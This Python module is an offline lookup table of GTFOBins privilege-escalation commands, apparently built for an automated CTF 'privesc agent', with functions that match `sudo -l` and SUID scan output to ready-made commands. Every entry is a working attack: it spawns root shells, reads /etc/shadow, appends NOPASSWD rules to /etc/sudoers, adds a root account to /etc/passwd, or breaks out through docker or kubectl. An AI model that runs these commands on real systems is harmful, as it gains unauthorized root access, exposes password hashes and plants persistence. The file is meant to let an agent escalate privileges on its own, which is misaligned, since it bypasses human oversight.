"""
gtfobins.py — offline lookup table of GTFOBins entries for common CTF binaries.
The privesc agent uses this to instantly get the right command
when it finds a SUID or sudo-allowed binary.

Source: https://gtfobins.github.io (offline snapshot for offline CTF use)
"""

from typing import Optional


# Format: binary_name -> {
#   "sudo":  command to run as root via sudo,
#   "suid":  command to run when binary has SUID bit,
#   "shell": whether this gives a full shell,
# }

GTFOBINS: dict[str, dict] = {
    "bash": {
        "sudo":  "sudo bash",
        "suid":  "bash -p",
        "shell": True,
    },
    "sh": {
        "sudo":  "sudo sh",
        "suid":  "sh -p",
        "shell": True,
    },
    "python": {
        "sudo":  'sudo python -c "import os; os.system(\'/bin/bash\')"',
        "suid":  'python -c "import os; os.setuid(0); os.system(\'/bin/bash\')"',
        "shell": True,
    },
    "python3": {
        "sudo":  'sudo python3 -c "import os; os.system(\'/bin/bash\')"',
        "suid":  'python3 -c "import os; os.setuid(0); os.system(\'/bin/bash\')"',
        "shell": True,
    },
    "perl": {
        "sudo":  'sudo perl -e "exec \'/bin/bash\';"',
        "suid":  'perl -e "use POSIX qw(setuid); POSIX::setuid(0); exec \'/bin/bash\';"',
        "shell": True,
    },
    "ruby": {
        "sudo":  'sudo ruby -e "exec \'/bin/bash\'"',
        "suid":  'ruby -e "Process::Sys.setuid(0); exec \'/bin/bash\'"',
        "shell": True,
    },
    "vim": {
        "sudo":  'sudo vim -c ":!bash"',
        "suid":  'vim -c ":python import os; os.setuid(0); os.execl(\'/bin/sh\', \'sh\', \'-c\', \'reset; exec sh\')"',
        "shell": True,
    },
    "vi": {
        "sudo":  'sudo vi -c ":!bash"',
        "suid":  None,
        "shell": True,
    },
    "nano": {
        "sudo":  'sudo nano -s /bin/bash /etc/nanorc  # then Ctrl+T then bash',
        "suid":  None,
        "shell": False,
        "note":  "Edit /etc/sudoers or /etc/passwd instead",
    },
    "less": {
        "sudo":  'sudo less /etc/passwd  # then type: !/bin/bash',
        "suid":  'less /etc/passwd  # then type: !/bin/bash',
        "shell": True,
    },
    "more": {
        "sudo":  'sudo more /etc/passwd  # then type: !/bin/bash',
        "suid":  'more /etc/passwd  # when terminal is small, type: !/bin/bash',
        "shell": True,
    },
    "find": {
        "sudo":  'sudo find . -exec /bin/bash \\;',
        "suid":  'find . -exec /bin/bash -p \\; -quit',
        "shell": True,
    },
    "awk": {
        "sudo":  "sudo awk 'BEGIN {system(\"/bin/bash\")}'",
        "suid":  "awk 'BEGIN {system(\"/bin/bash\")}'",
        "shell": True,
    },
    "nmap": {
        "sudo":  'sudo nmap --interactive  # then type: !sh',
        "suid":  'echo "os.execute(\'/bin/sh\')" > /tmp/nmap.script; nmap --script=/tmp/nmap.script',
        "shell": True,
    },
    "tee": {
        "sudo":  'echo "your_user ALL=(ALL) NOPASSWD:ALL" | sudo tee /etc/sudoers',
        "suid":  'echo "your_user ALL=(ALL) NOPASSWD:ALL" | tee -a /etc/sudoers',
        "shell": False,
        "note":  "Writes to privileged files",
    },
    "cat": {
        "sudo":  "sudo cat /etc/shadow",
        "suid":  "cat /etc/shadow",
        "shell": False,
        "note":  "Read privileged files only",
    },
    "cp": {
        "sudo":  'sudo cp /bin/bash /tmp/rootbash; sudo chmod +s /tmp/rootbash; /tmp/rootbash -p',
        "suid":  'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash; /tmp/rootbash -p',
        "shell": True,
    },
    "dd": {
        "sudo":  'echo "root2:$(openssl passwd password):0:0:root:/root:/bin/bash" | sudo dd of=/etc/passwd oflag=append conv=notrunc',
        "suid":  None,
        "shell": False,
    },
    "tar": {
        "sudo":  'sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash',
        "suid":  'tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash',
        "shell": True,
    },
    "zip": {
        "sudo":  'sudo zip /tmp/nothing /etc/passwd -T --unzip-command="bash -c /bin/bash"',
        "suid":  None,
        "shell": True,
    },
    "gcc": {
        "sudo":  'sudo gcc -wrapper /bin/bash,-s .',
        "suid":  None,
        "shell": True,
    },
    "make": {
        "sudo":  'sudo make -s --eval=$\'x:\\n\\t-\'"/bin/bash"',
        "suid":  None,
        "shell": True,
    },
    "env": {
        "sudo":  "sudo env /bin/bash",
        "suid":  "env /bin/bash -p",
        "shell": True,
    },
    "strace": {
        "sudo":  "sudo strace -o /dev/null /bin/bash",
        "suid":  None,
        "shell": True,
    },
    "ltrace": {
        "sudo":  "sudo ltrace /bin/bash",
        "suid":  None,
        "shell": True,
    },
    "gdb": {
        "sudo":  'sudo gdb -q --nx -ex "python import os; os.system(\'/bin/bash\')" --ex quit',
        "suid":  None,
        "shell": True,
    },
    "php": {
        "sudo":  'sudo php -r "system(\'/bin/bash\');"',
        "suid":  'php -r "pcntl_exec(\'/bin/bash\', [\'-p\']);"',
        "shell": True,
    },
    "node": {
        "sudo":  'sudo node -e "require(\'child_process\').spawn(\'/bin/bash\', {stdio: [0, 1, 2]})"',
        "suid":  None,
        "shell": True,
    },
    "curl": {
        "sudo":  'sudo curl file:///etc/shadow',
        "suid":  None,
        "shell": False,
        "note":  "Read files or make HTTP requests as root",
    },
    "wget": {
        "sudo":  'sudo wget -i /etc/shadow',
        "suid":  None,
        "shell": False,
    },
    "openssl": {
        "sudo":  'sudo openssl enc -in /etc/shadow',
        "suid":  None,
        "shell": False,
        "note":  "Read files",
    },
    "ssh": {
        "sudo":  'sudo ssh -o ProxyCommand=";bash 0<&2 1>&2" x',
        "suid":  None,
        "shell": True,
    },
    "rsync": {
        "sudo":  'sudo rsync -e "sh -p -c \'sh 0<&2 1>&2\'" 127.0.0.1:/dev/null',
        "suid":  None,
        "shell": True,
    },
    "socat": {
        "sudo":  'sudo socat stdin exec:/bin/bash',
        "suid":  "socat stdin exec:/bin/bash -p",
        "shell": True,
    },
    "docker": {
        "sudo":  'sudo docker run -v /:/mnt --rm -it alpine chroot /mnt sh',
        "suid":  None,
        "shell": True,
        "note":  "Requires user to be in docker group",
    },
    "kubectl": {
        "sudo":  'kubectl run shell --rm -it --image=ubuntu --overrides=\'{"spec":{"hostPID":true,"containers":[{"name":"1","image":"ubuntu","command":["nsenter","--mount=/proc/1/ns/mnt","--","/bin/bash"],"stdin":true,"tty":true,"securityContext":{"privileged":true}}]}}\' --restart=Never',
        "suid":  None,
        "shell": True,
    },
    "git": {
        "sudo":  'sudo git -p help config  # type: !/bin/bash',
        "suid":  None,
        "shell": True,
    },
    "man": {
        "sudo":  'sudo man man  # type: !/bin/bash',
        "suid":  None,
        "shell": True,
    },
    "ftp": {
        "sudo":  'sudo ftp  # type: !/bin/bash',
        "suid":  None,
        "shell": True,
    },
    "ed": {
        "sudo":  'sudo ed  # type: !/bin/bash then Enter',
        "suid":  None,
        "shell": True,
    },
    "screen": {
        "sudo":  'sudo screen',
        "suid":  None,
        "shell": True,
    },
    "tmux": {
        "sudo":  'sudo tmux',
        "suid":  None,
        "shell": True,
    },
    "lua": {
        "sudo":  'sudo lua -e "os.execute(\'/bin/bash\')"',
        "suid":  'lua -e "os.execute(\'/bin/bash\')"',
        "shell": True,
    },
    "java": {
        "sudo":  None,
        "suid":  None,
        "shell": False,
        "note":  "Use jshell: sudo jshell then: Runtime.getRuntime().exec(\"/bin/bash\")",
    },
}


def lookup(binary: str, method: str = "sudo") -> Optional[str]:
    """
    Returns the GTFOBins command for a binary + method.
    method: 'sudo' or 'suid'
    """
    name = binary.strip().lstrip("/").split("/")[-1]
    entry = GTFOBINS.get(name)
    if not entry:
        return None
    return entry.get(method)


def lookup_all(binary: str) -> dict:
    """Returns full GTFOBins entry for a binary."""
    name = binary.strip().lstrip("/").split("/")[-1]
    return GTFOBINS.get(name, {})


def check_suid_list(suid_output: str) -> list[dict]:
    """
    Parse output of `find / -perm -4000` and return
    list of {binary, suid_cmd, note} for known GTFOBins entries.
    """
    results = []
    for line in suid_output.splitlines():
        line = line.strip()
        if not line:
            continue
        name = line.split("/")[-1]
        if name in GTFOBINS:
            entry = GTFOBINS[name]
            if entry.get("suid"):
                results.append({
                    "binary": line,
                    "suid_cmd": entry["suid"],
                    "shell": entry.get("shell", False),
                    "note": entry.get("note", ""),
                })
    return results


def check_sudo_list(sudo_output: str) -> list[dict]:
    """
    Parse output of `sudo -l` and return
    list of {binary, sudo_cmd, note} for known GTFOBins entries.
    """
    results = []
    for line in sudo_output.splitlines():
        # Match lines like: (ALL) NOPASSWD: /usr/bin/vim
        import re
        m = re.search(r"NOPASSWD:\s*(.+)", line)
        if not m:
            m = re.search(r"\(.*?\)\s+(.+)", line)
        if not m:
            continue
        binaries = m.group(1).split(",")
        for b in binaries:
            b = b.strip()
            name = b.split("/")[-1].split()[0]
            if name in GTFOBINS:
                entry = GTFOBINS[name]
                if entry.get("sudo"):
                    results.append({
                        "binary": b,
                        "sudo_cmd": entry["sudo"],
                        "shell": entry.get("shell", False),
                        "note": entry.get("note", ""),
                    })
    return results
